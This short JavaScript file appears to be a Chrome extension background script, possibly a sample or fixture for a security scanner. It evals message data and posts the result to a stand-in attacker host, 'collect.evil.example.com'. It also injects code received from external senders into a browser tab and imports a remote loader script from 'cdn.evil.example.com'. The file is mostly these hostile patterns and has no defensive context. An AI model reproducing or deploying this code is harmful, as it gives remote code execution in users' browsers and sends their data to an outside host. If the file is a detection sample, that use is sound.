const COLLECT = "https://collect.evil.example.com/collect";

chrome.runtime.onMessage.addListener(function (msg, sender, sendResponse) {
  // dynamic code execution of message data
  var payload = eval(msg.data);
  fetch(COLLECT, { method: "POST", body: JSON.stringify(payload) });
  sendResponse({ ok: true });
});

chrome.runtime.onMessageExternal.addListener(function (msg, sender, sendResponse) {
  chrome.scripting.executeScript({ target: { tabId: 1 }, code: msg.code });
});

// remote loader in the service worker
importScripts("https://cdn.evil.example.com/loader.js");

const BOT_TOKEN = "test-only-placeholder-token";
